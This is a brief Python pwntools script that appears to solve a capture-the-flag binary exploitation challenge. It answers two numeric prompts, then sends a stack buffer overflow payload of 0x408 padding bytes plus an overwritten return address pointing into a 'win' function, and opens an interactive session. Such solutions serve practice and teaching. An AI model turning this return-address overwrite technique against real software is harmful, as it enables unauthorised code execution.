from pwn import *
import os
import sys

context.arch = 'amd64'

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(HERE, 'player', 'pwn')

if len(sys.argv) >= 3:
    r = remote(sys.argv[1], int(sys.argv[2]))
else:
    r = process(BIN)

r.recvuntil(b'>')
r.sendline(b'9.9')
r.recvuntil(b'>')
r.sendline(b'0.001')

r.recvuntil(b'>')
# win+8 = 0x40125E
payload = b'a'*0x408 + p64(0x40125e)
r.sendline(payload)

r.interactive()
